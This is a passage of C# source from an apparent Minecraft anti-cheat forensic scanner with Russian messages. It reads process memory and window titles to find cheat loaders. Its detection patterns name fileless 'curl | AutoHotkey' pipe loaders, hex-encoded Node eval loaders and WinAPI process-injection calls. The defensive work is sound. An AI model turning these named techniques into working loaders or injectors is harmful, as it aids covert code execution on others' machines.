                return "Бесфайловый AHK-лоадер через пайп (curl/iwr | AutoHotkey*.exe *) — скрипт исполняется напрямую из сети в RAM без файла на диске!";
            }
            m = AhkStdinFlagRx.Match(text);
            if (m.Success)
            {
                snippet = ExtractLineAroundMatch(text, m.Index, m.Length, 180);
                return "Запуск AutoHotkey с флагом stdin (*) — бесфайловое выполнение скрипта-лоадера из потока без .ahk на диске!";
            }
            m = PipeToInterpreterRx.Match(text);
            if (m.Success)
            {
                string mLow = m.Value.ToLowerInvariant();
                for (int i = 0; i < LegitInstallerUrlTokens.Length; i++)
                {
                    if (mLow.Contains(LegitInstallerUrlTokens[i])) return null;
                }
                snippet = ExtractLineAroundMatch(text, m.Index, m.Length, 180);
                return "Бесфайловая загрузка и запуск пейлоада по сети через пайп (curl/iwr http://... | интерпретатор)!";
            }
            return null;
        }

        // Detects AutoHotkey in-memory DllCall process-injection / shellcode stager code
        public static string DetectAhkInjectorCode(string text, out string snippet)
        {
            snippet = "";
            if (string.IsNullOrEmpty(text) || text.Length < 20) return null;
            string low = text.ToLowerInvariant();
            if (low.Contains("enjoy.bat") || low.Contains("mcsschecker") || low.Contains("detectahkinjectorcode")) return null;

            Match m = AhkDllCallInjectRx.Match(text);
            if (m.Success)
            {
                snippet = ExtractLineAroundMatch(text, m.Index, m.Length, 180);
                return "AHK-инжектор в памяти: DllCall с WinAPI инжекта (OpenProcess / VirtualAllocEx / WriteProcessMemory / CreateRemoteThread / LoadLibrary)!";
            }
            if (low.Contains("dllcall") && (low.Contains("winhttp.winhttprequest") || low.Contains("msxml2.xmlhttp")) &&
                (low.Contains("javaw") || low.Contains("virtualalloc") || low.Contains("kernel32")))
            {
                int idx = low.IndexOf("dllcall");
                snippet = ExtractLineAroundMatch(text, idx, 7, 180);
                return "Сетевой AHK-стейджер в памяти (WinHTTP/XMLHTTP + DllCall / kernel32 / javaw)!";
            }
            return null;
        }

        private static string ExtractLineAroundMatch(string text, int idx, int len, int maxOut)
        {
            int s = Math.Max(0, idx - 60);
            int e = Math.Min(text.Length, idx + len + 100);
            string sub = text.Substring(s, e - s).Replace('\r', ' ').Replace('\n', ' ').Trim();
            while (sub.Contains("  ")) sub = sub.Replace("  ", " ");
            if (sub.Length > maxOut) sub = sub.Substring(0, maxOut - 3) + "...";
            return sub;
        }

        private static readonly Regex NodeHexEvalRx = new Regex("eval\\s*\\(\\s*Buffer\\.from\\s*\\(\\s*['\"]([0-9a-fA-F]{48,})['\"]\\s*,\\s*['\"]hex['\"]\\s*\\)", RegexOptions.IgnoreCase | RegexOptions.Compiled);
        private static readonly Regex NodeB64EvalRx = new Regex("eval\\s*\\(\\s*Buffer\\.from\\s*\\(\\s*['\"]([A-Za-z0-9+/=]{48,})['\"]\\s*,\\s*['\"]base64['\"]\\s*\\)", RegexOptions.IgnoreCase | RegexOptions.Compiled);
        private static readonly Regex NodeInlineEvalRx = new Regex("\\bnode(?:\\.exe)?\\b[^\\r\\n]{0,40}(?:-e|--eval)\\s+[\"']?[^\\r\\n]{0,90}(?:eval\\s*\\(|Buffer\\.from\\s*\\(|koffi|VirtualAlloc|RtlMoveMemory)", RegexOptions.IgnoreCase | RegexOptions.Compiled);
        private static readonly Regex NpmInstallKoffiRx = new Regex("\\b(?:npm|pnpm|yarn|bun)\\s+(?:i|install|add)\\b[^\\r\\n]{0,40}\\b(?:koffi|ffi-napi|memoryjs)\\b", RegexOptions.IgnoreCase | RegexOptions.Compiled);
        private static readonly Regex SetxNodePathRx = new Regex("npm\\s+root\\s+-g[^\\r\\n]{0,80}setx\\s+node_path", RegexOptions.IgnoreCase | RegexOptions.Compiled);

        private static string TryDecodeHexText(string hex)
        {
            if (string.IsNullOrEmpty(hex) || hex.Length < 16) return "";
            try
            {
                int pairs = Math.Min(hex.Length / 2, 2048);
                byte[] b = new byte[pairs];
                for (int i = 0; i < pairs; i++)
                    b[i] = Convert.ToByte(hex.Substring(i * 2, 2), 16);
                string s = Encoding.UTF8.GetString(b);
                int printable = 0;
                for (int i = 0; i < s.Length; i++)
                    if (s[i] >= 32 && s[i] <= 126 || s[i] == '\r' || s[i] == '\n' || s[i] == '\t') printable++;
                if (s.Length > 0 && (printable * 100 / s.Length) >= 80) return s;
            }
            catch { }
            return "";
        }

        // Detects Node.js + koffi FFI shellcode loaders: "npm install -g koffi", "setx NODE_PATH", "node -e eval(Buffer.from('hex','hex'))"
        public static string DetectNodeKoffiLoader(string text, out string snippet, out string decodedJs)
        {
            snippet = "";
            decodedJs = "";
            if (string.IsNullOrEmpty(text) || text.Length < 14) return null;
            string low = text.ToLowerInvariant();
            if (low.Contains("enjoy.bat") || low.Contains("mcsschecker") || low.Contains("detectnodekoffiloader") || low.Contains("detectfilelesspipeloader"))
                return null;

            Match m = NodeHexEvalRx.Match(text);
            if (m.Success)
            {
                snippet = ExtractLineAroundMatch(text, m.Index, Math.Min(m.Length, 120), 180);
                decodedJs = TryDecodeHexText(m.Groups[1].Value);
                return "Hex-закодированный Node.js лоадер: eval(Buffer.from('<hex>','hex')) — скрытый FFI/koffi инжектор шеллкода!";
            }
            m = NodeB64EvalRx.Match(text);
            if (m.Success)
            {
                snippet = ExtractLineAroundMatch(text, m.Index, Math.Min(m.Length, 120), 180);
                try { decodedJs = Encoding.UTF8.GetString(Convert.FromBase64String(m.Groups[1].Value)); } catch { }
                return "Base64-закодированный Node.js лоадер: eval(Buffer.from('<b64>','base64')) — скрытый JS-инжектор!";
            }
            m = NodeInlineEvalRx.Match(text);
            if (m.Success)
            {
                snippet = ExtractLineAroundMatch(text, m.Index, m.Length, 180);
                return "Запуск скрытого Node.js-лоадера через node -e (eval / Buffer.from / koffi)!";
            }
            m = NpmInstallKoffiRx.Match(text);
            if (m.Success)
            {
                snippet = ExtractLineAroundMatch(text, m.Index, m.Length, 180);
                return "Установка FFI-библиотеки Node.js для инжекта (npm install koffi / ffi-napi / memoryjs)!";
            }
            m = SetxNodePathRx.Match(text);
            if (m.Success)
            {
                snippet = ExtractLineAroundMatch(text, m.Index, m.Length, 180);
                return "Настройка глобального NODE_PATH через npm root -g — шаг установки Node.js/koffi чит-лоадера!";
            }
            if (low.Contains("koffi") &&
                (low.Contains("virtualalloc") || low.Contains("rtlmovememory") || low.Contains("createthread") ||
                 low.Contains("openprocess") || low.Contains("writeprocessmemory") || low.Contains("createremotethread") ||
                 low.Contains("waitforsingleobject") || low.Contains("kernel32.dll")))
            {
                int idx = low.IndexOf("koffi");
                snippet = ExtractLineAroundMatch(text, idx, 5, 180);
                return "Node.js + koffi FFI-инжектор в памяти (kernel32.dll: VirtualAlloc / RtlMoveMemory / CreateThread)!";
            }
            return null;
        }

        // Fast loaded-module check for live node.exe (detects koffi.node / ffi_bindings.node / memoryjs.node without full RAM scan)
        public static string FindLoadedModuleSubstring(int pid, string[] needles)
        {
            if (pid <= 4 || needles == null || needles.Length == 0) return null;
            try
            {
                Process proc = Process.GetProcessById(pid);
                foreach (ProcessModule pm in proc.Modules)
                {
                    string fn = (pm.FileName ?? "").ToLowerInvariant();
                    for (int i = 0; i < needles.Length; i++)
                        if (fn.Contains(needles[i])) return pm.FileName;
                }
            }
            catch { }
            return null;
        }

        private static readonly string[] HighConfHostPatterns = new string[]
        {
            "system loader", "systemloader", "system_loader", "system-loader", "systemdlc", "system_dlc",
            "nightdlc", "nightlydlc", "spectadlc", "divinedlc", "zenithdlc", "funtimedlc", "holydlc",
            "nursultan", "expensive.su", "celestialclient", "vape.gg", "slinky.gg", "doomsdayclient",
            "catlavan", "evaware", "rockstar.moscow", "wexside", "akrien", "extremeinjector", "cheatengine",
            "xenos64", "xenos.exe"
        };

        // Fast read-only RAM scanner for Python/IDLE, explorer.exe, DPS and PcaSvc services (catches closed loaders & System Loader after "Очистка"!)
        public static void ScanAuxiliaryProcessRam(int pid, string procName, string role, List<ForensicAlert> outAlerts, List<TimelineEvent> timeline)
        {
            if (pid <= 4 || pid == Process.GetCurrentProcess().Id) return;
            IntPtr hProc = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, false, pid);
            if (hProc == IntPtr.Zero)
            {
                int err = Marshal.GetLastWin32Error();
                if (role == "python" && err == 5 && procName != null && procName.ToLowerInvariant().StartsWith("pythonw"))
                {
                    ForensicAlert a = new ForensicAlert();
                    a.Source = "python";
                    a.Severity = "high";
                    a.Title = string.Format("[Elevated IDLE] Процесс {0} (PID {1}) запущен ОТ ИМЕНИ АДМИНИСТРАТОРА!", procName, pid);
                    a.Detail = "OpenProcess вернул Access Denied (5) на pythonw.exe — точная сигнатура запуска Python IDLE от имени Администратора (инструкция SystemDLC). Запустите enjoy от Админа для дампа его RAM!";
                    a.Path = string.Format("{0} (PID {1}, Elevated)", procName, pid);
                    a.Timestamp = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss");
                    outAlerts.Add(a);
                }
                else if (role == "ahk" && err == 5)
                {
                    ForensicAlert a = new ForensicAlert();
                    a.Source = "ahk";
                    a.Severity = "high";
                    a.Title = string.Format("[Elevated AHK] {0} (PID {1}) запущен ОТ ИМЕНИ АДМИНИСТРАТОРА!", procName, pid);
                    a.Detail = "OpenProcess вернул Access Denied (5) на AutoHotkey — характерно для AHK-лоадеров (инструкция «Запуск только от имени администратора!»). Запустите enjoy от Админа для дампа его RAM!";
                    a.Path = string.Format("{0} (PID {1}, Elevated)", procName, pid);
                    a.Timestamp = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss");
                    outAlerts.Add(a);
                }
                else if (role == "node" && err == 5)
                {
                    ForensicAlert a = new ForensicAlert();
                    a.Source = "node";
                    a.Severity = "high";
                    a.Title = string.Format("[Elevated Node] {0} (PID {1}) запущен ОТ ИМЕНИ АДМИНИСТРАТОРА!", procName, pid);
                    a.Detail = "OpenProcess вернул Access Denied (5) на подозрительный node.exe — запустите enjoy от Админа для дампа его RAM!";
                    a.Path = string.Format("{0} (PID {1}, Elevated)", procName, pid);
                    a.Timestamp = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss");
                    outAlerts.Add(a);
                }
                return;
            }

            Stopwatch sw = Stopwatch.StartNew();
            HashSet<string> seen = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            List<DateTime> dpsCurlTimes = (role == "dps") ? new List<DateTime>() : null;
            List<KeyValuePair<string, DateTime>> dpsAhkRuns = (role == "dps") ? new List<KeyValuePair<string, DateTime>>() : null;
            try
            {
                ulong addr = 0x10000;
                ulong maxAddr = IntPtr.Size == 8 ? 0x00007FFFFFFF0000UL : 0x7FFF0000UL;
                const int CHUNK_SIZE = 2 * 1024 * 1024;
                ulong maxBytes = (role == "console") ? (64UL * 1024UL * 1024UL) : ((role == "python" || role == "ahk" || role == "node") ? (180UL * 1024UL * 1024UL) : (260UL * 1024UL * 1024UL));
                int maxMs = (role == "console") ? 600 : ((role == "python" || role == "ahk" || role == "node") ? 1800 : 1500);
                byte[] buf = new byte[CHUNK_SIZE];
                ulong totalRead = 0;

                MEMORY_BASIC_INFORMATION mbi;
                uint mbiSize = (uint)Marshal.SizeOf(typeof(MEMORY_BASIC_INFORMATION));
                Regex dpsRx = (role == "dps") ? new Regex("!!([^!\\r\\n\\\\/:*?\"<>|]{3,64}\\.exe)!(\\d{4}/\\d{2}/\\d{2}:\\d{2}:\\d{2}:\\d{2})!", RegexOptions.IgnoreCase) : null;

                while (addr < maxAddr && totalRead < maxBytes && sw.ElapsedMilliseconds < maxMs)
                {
                    IntPtr qRes = VirtualQueryEx(hProc, (IntPtr)addr, out mbi, mbiSize);
                    if (qRes == IntPtr.Zero) break;

                    ulong regionBase = (ulong)mbi.BaseAddress.ToInt64();
                    ulong regionSize = (ulong)mbi.RegionSize.ToInt64();
                    if (regionSize == 0) break;
                    ulong nextAddr = regionBase + regionSize;
                    if (nextAddr <= addr) break;
                    addr = nextAddr;

                    if (mbi.State != MEM_COMMIT || mbi.Type != MEM_PRIVATE) continue;
                    if ((mbi.Protect & PAGE_NOACCESS) != 0 || (mbi.Protect & PAGE_GUARD) != 0) continue;

                    ulong offset = 0;
                    while (offset < regionSize && totalRead < maxBytes && sw.ElapsedMilliseconds < maxMs)
                    {
                        int toRead = (int)Math.Min((ulong)CHUNK_SIZE, regionSize - offset);
                        IntPtr bytesReadPtr;
                        if (!ReadProcessMemory(hProc, (IntPtr)(regionBase + offset), buf, (IntPtr)toRead, out bytesReadPtr)) break;
                        int n = bytesReadPtr.ToInt32();
                        if (n <= 0) break;
                        totalRead += (ulong)n;
                        offset += (ulong)toRead;

                        if (IsMostlyZeroSample(buf, n)) continue;

                        string ascii = ExtractAsciiClean(buf, n);
                        string utf16 = ExtractUtf16Clean(buf, n);

                        if (role == "python")
                        {
                            string obf = DetectObfuscatedPythonLoader(ascii) ?? DetectObfuscatedPythonLoader(utf16);
                            if (obf != null && seen.Add("py_obf"))
                            {
                                ForensicAlert a = new ForensicAlert();
                                a.Source = "python";
                                a.Severity = "high";
                                a.Title = string.Format("[Python RAM] Инжектор/лоадер в памяти {0} (PID {1})", procName, pid);
                                a.Detail = obf;
                                a.Path = string.Format("{0} (PID {1})", procName, pid);
                                a.Timestamp = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss");
                                outAlerts.Add(a);
                            }
                            ScanHighConfInText(ascii, "python", "[Python RAM]", procName, pid, seen, outAlerts);
                            ScanHighConfInText(utf16, "python", "[Python RAM]", procName, pid, seen, outAlerts);
                        }
                        else if (role == "ahk")
                        {
                            string ahkSnip;
                            string ahkHit = DetectAhkInjectorCode(ascii, out ahkSnip) ?? DetectAhkInjectorCode(utf16, out ahkSnip);
                            if (ahkHit != null && seen.Add("ahk_inj"))
                            {
                                ForensicAlert a = new ForensicAlert();
                                a.Source = "ahk";
                                a.Severity = "high";
                                a.Title = string.Format("[AHK RAM] Инжектор/стейджер в памяти {0} (PID {1})!", procName, pid);
                                a.Detail = ahkHit;
                                a.Path = string.Format("{0} (PID {1})", procName, pid);
                                a.Timestamp = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss");
                                if (!string.IsNullOrEmpty(ahkSnip)) a.ContextLines.Add(">> " + ahkSnip);
                                outAlerts.Add(a);
                            }
                            string pipeSnip;
                            string pipeHit = DetectFilelessPipeLoader(ascii, out pipeSnip) ?? DetectFilelessPipeLoader(utf16, out pipeSnip);
                            if (pipeHit != null && seen.Add("ahk_pipe"))
                            {
                                ForensicAlert a = new ForensicAlert();
                                a.Source = "ahk";
                                a.Severity = "high";
                                a.Title = string.Format("[AHK RAM] Команда бесфайлового AHK-лоадера в памяти {0} (PID {1})!", procName, pid);
                                a.Detail = pipeHit + (string.IsNullOrEmpty(pipeSnip) ? "" : (" | " + pipeSnip));
                                a.Path = string.Format("{0} (PID {1})", procName, pid);
                                a.Timestamp = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss");
                                if (!string.IsNullOrEmpty(pipeSnip)) a.ContextLines.Add(">> " + pipeSnip);
                                outAlerts.Add(a);
                            }
                            ScanHighConfInText(ascii, "ahk", "[AHK RAM]", procName, pid, seen, outAlerts);
                            ScanHighConfInText(utf16, "ahk", "[AHK RAM]", procName, pid, seen, outAlerts);
                        }
                        else if (role == "node")
                        {
                            string nSnip, nDec;
                            string nHit = DetectNodeKoffiLoader(ascii, out nSnip, out nDec) ?? DetectNodeKoffiLoader(utf16, out nSnip, out nDec);
                            if (nHit != null && seen.Add("node_koffi"))
                            {
                                ForensicAlert a = new ForensicAlert();
                                a.Source = "node";
                                a.Severity = "high";
                                a.Title = string.Format("[Node RAM] koffi/FFI-лоадер в памяти {0} (PID {1})!", procName, pid);
                                a.Detail = nHit;
                                a.Path = string.Format("{0} (PID {1})", procName, pid);
                                a.Timestamp = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss");
                                if (!string.IsNullOrEmpty(nSnip)) a.ContextLines.Add(">> " + nSnip);
                                if (!string.IsNullOrEmpty(nDec))
                                {
                                    a.ContextLines.Add("");
                                    a.ContextLines.Add("── декодированный JS-пейлоад ──");
                                    foreach (string dl in nDec.Split(new char[] { '\r', '\n' }, StringSplitOptions.RemoveEmptyEntries))
                                        a.ContextLines.Add("   " + dl);
                                }
                                outAlerts.Add(a);
                            }
                            ScanHighConfInText(ascii, "node", "[Node RAM]", procName, pid, seen, outAlerts);
                            ScanHighConfInText(utf16, "node", "[Node RAM]", procName, pid, seen, outAlerts);
                        }
                        else if (role == "console")
                        {
                            string pipeSnip;
                            string pipeHit = DetectFilelessPipeLoader(utf16, out pipeSnip) ?? DetectFilelessPipeLoader(ascii, out pipeSnip);
                            if (pipeHit != null && seen.Add("con_pipe|" + pipeSnip))
                            {
                                ForensicAlert a = new ForensicAlert();
                                a.Source = "console";
                                a.Severity = "high";
                                a.Title = string.Format("[Консоль RAM] Бесфайловая команда лоадера в буфере {0} (PID {1})!", procName, pid);
                                a.Detail = pipeHit + (string.IsNullOrEmpty(pipeSnip) ? "" : (" | " + pipeSnip));
                                a.Path = string.Format("{0} (PID {1})", procName, pid);
                                a.Timestamp = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss");
                                if (!string.IsNullOrEmpty(pipeSnip)) a.ContextLines.Add(">> " + pipeSnip);
                                outAlerts.Add(a);
                            }
                            string nSnip, nDec;
                            string nHit = DetectNodeKoffiLoader(utf16, out nSnip, out nDec) ?? DetectNodeKoffiLoader(ascii, out nSnip, out nDec);
                            if (nHit != null && seen.Add("con_node|" + nSnip))
                            {
                                ForensicAlert a = new ForensicAlert();
                                a.Source = "console";
                                a.Severity = "high";
                                a.Title = string.Format("[Консоль RAM] Node.js / koffi лоадер в буфере {0} (PID {1})!", procName, pid);
                                a.Detail = nHit + (string.IsNullOrEmpty(nSnip) ? "" : (" | " + nSnip));
                                a.Path = string.Format("{0} (PID {1})", procName, pid);
                                a.Timestamp = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss");
                                if (!string.IsNullOrEmpty(nSnip)) a.ContextLines.Add(">> " + nSnip);
                                if (!string.IsNullOrEmpty(nDec))
                                {
                                    a.ContextLines.Add("");
                                    a.ContextLines.Add("── декодированный JS-пейлоад ──");
                                    foreach (string dl in nDec.Split(new char[] { '\r', '\n' }, StringSplitOptions.RemoveEmptyEntries))
                                        a.ContextLines.Add("   " + dl);
                                }
                                outAlerts.Add(a);
                            }
                        }
                        else if (role == "explorer")
                        {
                            ScanHighConfInText(ascii, "explorer", "[Explorer RAM]", procName, pid, seen, outAlerts);
                            ScanHighConfInText(utf16, "explorer", "[Explorer RAM]", procName, pid, seen, outAlerts);
                            if ((utf16.IndexOf("IDLE Shell 3.", StringComparison.OrdinalIgnoreCase) >= 0 ||
                                 ascii.IndexOf("IDLE Shell 3.", StringComparison.OrdinalIgnoreCase) >= 0) &&
                                seen.Add("exp_idle"))
                            {
                                ForensicAlert a = new ForensicAlert();
                                a.Source = "explorer";
                                a.Severity = "medium";
                                a.Title = "[Explorer RAM] След окна Python IDLE Shell в памяти Проводника";
                                a.Detail = "В памяти explorer.exe сохранилось упоминание окна IDLE Shell 3.x (используется для скрытого Python-инжекта).";
                                a.Path = string.Format("explorer.exe (PID {0})", pid);
                                a.Timestamp = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss");
                                outAlerts.Add(a);
                            }
                        }
                        else if (role == "dps")
                        {
                            foreach (Match m in dpsRx.Matches(ascii))
                            {
                                string exeName = m.Groups[1].Value;
                                string rawTs = m.Groups[2].Value;
                                string exeLow = exeName.ToLowerInvariant();
                                if (!seen.Add("dps|" + exeLow + "|" + rawTs)) continue;

                                DateTime parsedUtc = DateTime.MinValue;
                                DateTime localTs = DateTime.MinValue;
                                if (DateTime.TryParseExact(rawTs, "yyyy/MM/dd:HH:mm:ss", CultureInfo.InvariantCulture, DateTimeStyles.AssumeUniversal | DateTimeStyles.AdjustToUniversal, out parsedUtc))
                                    localTs = parsedUtc.ToLocalTime();

                                foreach (string hp in HighConfHostPatterns)
                                {
                                    if (exeLow.Contains(hp.Replace(" ", "")) || exeLow.Contains(hp))
                                    {
                                        ForensicAlert a = new ForensicAlert();
                                        a.Source = "dps";
                                        a.Severity = "high";
                                        a.Title = "[DPS RAM] След закрытого чит-лоадера: " + exeName;
                                        a.Detail = "Служба DPS сохранила факт запуска исполняемого файла в оперативной памяти (переживает удаление и очистку).";
                                        a.Path = exeName + " (DPS PID " + pid + ")";
                                        a.Timestamp = localTs > DateTime.MinValue ? localTs.ToString("yyyy-MM-dd HH:mm:ss") : rawTs;
                                        outAlerts.Add(a);
                                        if (timeline != null && localTs > DateTime.MinValue)
                                        {
                                            TimelineEvent te = new TimelineEvent();
                                            te.Timestamp = localTs.ToString("yyyy-MM-dd HH:mm:ss");
                                            te.Source = "DPS"; te.Action = "Запуск (ЧИТ: " + exeName + ")"; te.Target = exeName; te.Severity = "high";
                                            timeline.Add(te);
                                        }
                                        break;
                                    }
                                }

                                if (exeLow == "pythonw.exe" || exeLow == "python.exe" || exeLow == "py.exe" || exeLow == "pyw.exe")
                                {
                                    if (timeline != null && localTs > DateTime.MinValue)
                                    {
                                        TimelineEvent te = new TimelineEvent();
                                        te.Timestamp = localTs.ToString("yyyy-MM-dd HH:mm:ss");
                                        te.Source = "DPS"; te.Action = "Запуск Python (" + exeName + ")"; te.Target = exeName; te.Severity = "medium";
                                        timeline.Add(te);
                                    }
                                    if (exeLow == "pythonw.exe" && seen.Add("dps_pyw"))
                                    {
                                        ForensicAlert a = new ForensicAlert();
                                        a.Source = "dps";
                                        a.Severity = "medium";
                                        a.Title = "[DPS RAM] Зафиксирован запуск pythonw.exe (IDLE / фоновый Python)";
                                        a.Detail = "Запись в памяти службы DPS подтверждает запуск pythonw.exe (даже если Prefetch/BAM очищены).";
                                        a.Path = exeName + " (DPS PID " + pid + ")";
                                        a.Timestamp = localTs > DateTime.MinValue ? localTs.ToString("yyyy-MM-dd HH:mm:ss") : rawTs;
                                        outAlerts.Add(a);
                                    }
                                }
                                else if (exeLow == "curl.exe" && localTs > DateTime.MinValue)
                                {
                                    dpsCurlTimes.Add(localTs);
                                }
                                else if (IsAutoHotkeyExeName(exeLow) && localTs > DateTime.MinValue)
                                {
                                    dpsAhkRuns.Add(new KeyValuePair<string, DateTime>(exeName, localTs));
                                    if (timeline != null)
                                    {
                                        TimelineEvent te = new TimelineEvent();
                                        te.Timestamp = localTs.ToString("yyyy-MM-dd HH:mm:ss");
                                        te.Source = "DPS"; te.Action = "Запуск AutoHotkey (" + exeName + ")"; te.Target = exeName; te.Severity = "medium";
                                        timeline.Add(te);
                                    }
                                }
                                else if ((exeLow == "javaw.exe" || exeLow == "java.exe") && timeline != null && localTs > DateTime.MinValue)
                                {
                                    TimelineEvent te = new TimelineEvent();
                                    te.Timestamp = localTs.ToString("yyyy-MM-dd HH:mm:ss");
                                    te.Source = "DPS"; te.Action = "Запуск JVM (" + exeName + ")"; te.Target = exeName; te.Severity = "info";
                                    timeline.Add(te);
                                }
                            }
                            ScanHighConfInText(ascii, "dps", "[DPS RAM]", "DPS", pid, seen, outAlerts);
                            ScanHighConfInText(utf16, "dps", "[DPS RAM]", "DPS", pid, seen, outAlerts);
                        }
                        else if (role == "pcasvc")
                        {
                            ScanHighConfInText(ascii, "pcasvc", "[PcaSvc RAM]", "PcaSvc", pid, seen, outAlerts);
                            ScanHighConfInText(utf16, "pcasvc", "[PcaSvc RAM]", "PcaSvc", pid, seen, outAlerts);
                        }
                    }
                }

                // DPS temporal correlation: curl.exe + AutoHotkey*.exe within <= 20s (survives closed CMD & cleared Prefetch/BAM!)
                if (role == "dps" && dpsCurlTimes != null && dpsAhkRuns != null && dpsCurlTimes.Count > 0 && dpsAhkRuns.Count > 0)
                {
                    bool reportedDpsPipe = false;
                    foreach (KeyValuePair<string, DateTime> ahk in dpsAhkRuns)
                    {
                        foreach (DateTime ct in dpsCurlTimes)
                        {
                            double delta = Math.Abs((ahk.Value - ct).TotalSeconds);
                            if (delta <= 20.0)
                            {
                                ForensicAlert a = new ForensicAlert();
                                a.Source = "dps";
                                a.Severity = "high";
                                a.Title = "[DPS RAM] Связка curl.exe + AutoHotkey (бесфайловый AHK-лоадер!)";
                                a.Detail = string.Format("В памяти службы DPS curl.exe ({0}) и {1} ({2}) запущены с разницей {3:F0}с — точная сигнатура «curl http://... | AutoHotkeyU64.exe *»!",
                                    ct.ToString("yyyy-MM-dd HH:mm:ss"), ahk.Key, ahk.Value.ToString("yyyy-MM-dd HH:mm:ss"), delta);
                                a.Path = string.Format("curl.exe -> {0} (DPS PID {1})", ahk.Key, pid);
                                a.Timestamp = ahk.Value.ToString("yyyy-MM-dd HH:mm:ss");
                                outAlerts.Add(a);
                                if (timeline != null)
                                {
                                    TimelineEvent te = new TimelineEvent();
                                    te.Timestamp = ahk.Value.ToString("yyyy-MM-dd HH:mm:ss");
                                    te.Source = "DPS"; te.Action = "Связка curl | AutoHotkey (бесфайловый инжект)"; te.Target = ahk.Key; te.Severity = "high";
                                    timeline.Add(te);
                                }
                                reportedDpsPipe = true;
                                break;
                            }
                        }
                        if (reportedDpsPipe) break;
                    }
                }
            }
            catch { }
            finally { CloseHandle(hProc); }
        }

        private static string ExtractAsciiClean(byte[] buf, int n)
        {
            char[] c = new char[n];
            for (int i = 0; i < n; i++)
            {
                byte b = buf[i];
                c[i] = (b >= 32 && b <= 126) ? (char)b : ' ';
            }
            return new string(c);
        }

        private static string ExtractUtf16Clean(byte[] buf, int n)
        {
            int len = n / 2;
            char[] c = new char[len];
            for (int i = 0; i < len; i++)
            {
                ushort ch = (ushort)(buf[i * 2] | (buf[i * 2 + 1] << 8));
                c[i] = ((ch >= 32 && ch <= 126) || (ch >= 0x0410 && ch <= 0x044F) || ch == 0x0401 || ch == 0x0451) ? (char)ch : ' ';
            }
            return new string(c);
        }

        private static void ScanHighConfInText(string text, string src, string tag, string procName, int pid, HashSet<string> seen, List<ForensicAlert> outAlerts)
        {
            if (string.IsNullOrEmpty(text)) return;
            foreach (string hp in HighConfHostPatterns)
            {
                int idx = text.IndexOf(hp, StringComparison.OrdinalIgnoreCase);
                while (idx >= 0)
                {
                    int from = Math.Max(0, idx - 48);
                    int to = Math.Min(text.Length, idx + hp.Length + 64);
                    string ctx = text.Substring(from, to - from);
                    string ctxLow = ctx.ToLowerInvariant();
                    // Ignore our own tool / checker script / workspace references
                    bool isSelf = ctxLow.Contains("enjoy.bat") || ctxLow.Contains("mc_checker") ||
                                  ctxLow.Contains("mcsschecker") || ctxLow.Contains("antigravity") ||
                                  ctxLow.Contains("highconfhostpatterns") || ctxLow.Contains("transcript");
                    if (!isSelf && seen.Add(src + "|" + hp))
                    {
                        string cleanSnip = Regex.Replace(ctx, "\\s+", " ").Trim();
                        ForensicAlert a = new ForensicAlert();
                        a.Source = src;
                        a.Severity = "high";
                        a.Title = string.Format("{0} След чит-лоадера: {1}", tag, hp);
                        a.Detail = cleanSnip.Length > 180 ? cleanSnip.Substring(0, 180) + "..." : cleanSnip;
                        a.Path = string.Format("{0} (PID {1})", procName, pid);
                        a.Timestamp = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss");
                        outAlerts.Add(a);
                        break;
                    }
                    idx = text.IndexOf(hp, idx + hp.Length, StringComparison.OrdinalIgnoreCase);
                }
            }
        }

        private static readonly string[] IgnoredHostProcs = new string[]
        {
            "powershell", "pwsh", "cmd", "windowsterminal", "openconsole", "code", "antigravity",
            "claude", "chatgpt", "cursor", "windsurf", "obsidian", "notion",
            "devenv", "rider64", "idea64", "pycharm64", "javaw", "java", "system", "idle", "registry", "csrss", "lsass", "smss", "wininit"
        };

        private static bool IsBrowserProcess(string procName)
        {
            if (string.IsNullOrEmpty(procName)) return false;
            string low = Path.GetFileNameWithoutExtension(procName).ToLowerInvariant();
            return low == "firefox" || low == "chrome" || low == "msedge" || low == "browser" ||
                   low == "opera" || low == "brave" || low == "vivaldi" || low == "waterfox" || low == "zen";
        }

        private static bool IsIgnoredHostProcess(string procName)
        {
            if (string.IsNullOrEmpty(procName)) return true;
            string low = Path.GetFileNameWithoutExtension(procName).ToLowerInvariant();
            for (int i = 0; i < IgnoredHostProcs.Length; i++)
                if (low == IgnoredHostProcs[i]) return true;
            return false;
        }

        // Enumerates ALL desktop windows: catches cheat/loader titles (e.g. "System Control Panel", "Where to inject?", "System Client - Advanced Minecraft Client", "IDLE Shell 3.") & returns visible GUI PIDs!
        public static List<int> ScanAllWindowTitlesAndCollectGuiPids(List<ForensicAlert> outAlerts)
        {
            HashSet<int> guiPids = new HashSet<int>();
            HashSet<string> seenTitles = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            int selfPid = Process.GetCurrentProcess().Id;

            string[][] winSigs = new string[][]
            {
                new string[] { "system " + "control panel", "Открыто окно консоли System Control Panel (SystemDLC)!", "high" },
                new string[] { "system " + "injection", "Открыто окно System Injection (SystemDLC)!", "high" },
                new string[] { "where to " + "inject?", "Открыт диалог инжекта «Where to inject?» (SystemDLC)!", "high" },
                new string[] { "system " + "loader", "Открыто окно лоадера System Loader (SystemDLC)!", "high" },
                new string[] { "system client - " + "advanced minecraft", "Открыта вкладка/окно System Client (systemdlc.com)!", "high" },
                new string[] { "select minecraft " + "window", "Открыто окно выбора процесса Minecraft в лоадере!", "high" },
                new string[] { "idle shell 3.", "Открыто окно Python IDLE Shell!", "high" },
                new string[] { "cheat " + "engine", "Открыто окно Cheat Engine!", "high" },
                new string[] { "extreme " + "injector", "Открыто окно Extreme Injector!", "high" },
                new string[] { "xenos " + "injector", "Открыто окно Xenos Injector!", "high" }
            };

            try
            {
                EnumWindows(delegate(IntPtr hWnd, IntPtr lParam)
                {
                    try
                    {
                        uint pidU;
                        GetWindowThreadProcessId(hWnd, out pidU);
                        int wPid = (int)pidU;
